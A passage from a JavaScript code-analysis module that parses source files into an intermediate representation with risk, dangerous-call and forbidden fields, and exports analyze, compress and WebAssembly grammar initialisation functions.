        const reason = facts?.error || "source did not parse; IR fell back to text heuristics";
        return facts?.parseError ? { ast: false, reason, parseError: facts.parseError } : { ast: false, reason };
    }

    const compressed = { ast: true };
    const put = (key, value) => {
        if (Array.isArray(value) && value.length > 0) compressed[key] = value;
    };

    put("routes", facts.routes);
    put("exports", facts.exports);
    put("imports", facts.imports);
    put("env", facts.env);
    put("operations", Object.entries(facts.operations || {})
        .filter(([, enabled]) => enabled)
        .map(([name]) => name));

    const calls = {};
    for (const [bucket, entries] of Object.entries(facts.calls || {})) {
        if (Array.isArray(entries) && entries.length > 0) calls[bucket] = entries;
    }
    if (Object.keys(calls).length > 0) compressed.calls = calls;

    put("dangerous", facts.dangerous);
    put("riskSignals", (facts.riskSignals || []).map(s => `${s.signal}:${s.evidence}@${s.line}`));

    return compressed;
}

// Code nested thousands of levels deep overflows the stack of the recursive
// extractors; it gets the same text-heuristic IR as a file that did not parse.
function extractFacts(content, opts) {
    if (opts.ci) {
        return { ...AstFacts.emptyFacts(), error: "CI pipeline configuration: checked with text patterns only, not parsed" };
    }
    if (!opts.supported) {
        return {
            ...AstFacts.emptyFacts(),
            error: opts.extension
                ? `unsupported file type: ${opts.extension} (supported: ${Object.keys(EXTENSION_LANGUAGES).join(" ")})`
                : `unsupported language: ${opts.requested} (supported: ${LANGUAGES.join(", ")})`
        };
    }
    try {
        return opts.language === "python" ? PythonFacts.extract(content)
            : opts.language === "rust" ? RustFacts.extract(content, { target: opts.target })
                : AstFacts.extract(content, opts.language);
    } catch (error) {
        if (!(error instanceof RangeError)) throw error;
        return { ...AstFacts.emptyFacts(), error: "source is nested too deeply to analyze" };
    }
}

function analyze(content, options = {}) {
    const opts = readOptions(options);
    const facts = boundFacts(markSuspiciousText(extractFacts(content, opts), content));

    return {
        target: opts.target,
        language: opts.language,
        objective: inferObjective(content, opts.consecutiveFailures, facts),
        constraints: inferConstraints(opts.target, opts.consecutiveFailures),
        risk: inferRisk(opts.target, content, facts, opts.language, opts.supported, opts.ci),
        pressure: opts.pressure,
        confidence: opts.confidence,
        budget: opts.budget,
        forbidden: inferForbidden(content, facts, opts.language, opts.ci),
        summary: summarize(content, facts, opts.language),
        analysisStatus: facts.ast === true ? 'complete' : 'incomplete',
        facts
    };
}

function compress(ir) {
    return {
        analysisStatus: ir.facts?.ast === true ? 'complete' : 'incomplete',
        language: ir.language || "javascript",
        mission: {
            target: ir.target,
            objective: ir.objective
        },
        world: {
            pressure: ir.pressure,
            confidence: ir.confidence,
            budget: ir.budget,
            risk: ir.risk
        },
        constraints: ir.constraints,
        forbidden: ir.forbidden,
        summary: ir.summary,
        facts: compressFacts(ir.facts)
    };
}

function expandDecision(decision, sourceIr) {
    return {
        action: decision.action,
        patch: decision.patch,
        target: sourceIr.target,
        objective: sourceIr.objective,
        confidence: sourceIr.confidence,
        pressure: sourceIr.pressure
    };
}

// Loads the bundled WebAssembly grammars. Without arguments only JavaScript is
// loaded; pass e.g. { languages: ["typescript", "tsx"] } before calling the
// synchronous analyze() on TypeScript. analyze() has no other parser.
async function initializeWasm(options = {}) {
    const requested = Array.isArray(options?.languages) ? options.languages : ["javascript"];
    for (const language of requested) {
        const resolved = resolveLanguage(language, null);
        if (!resolved.supported) {
            throw new Error(`Unsupported language: ${language} (supported: ${LANGUAGES.join(", ")})`);
        }
        await TreeParser.initWasm(resolved.language);
    }
}

async function analyzeAsync(content, options = {}) {
    const opts = readOptions(options);
    if (opts.supported) await TreeParser.initWasm(opts.language);
    return analyze(content, options);
}

module.exports = {
    analyze,
    analyzeAsync,
    compress,
    compressFacts,
    expandDecision,
    DEFAULTS,
    LANGUAGES,
    initializeWasm
};
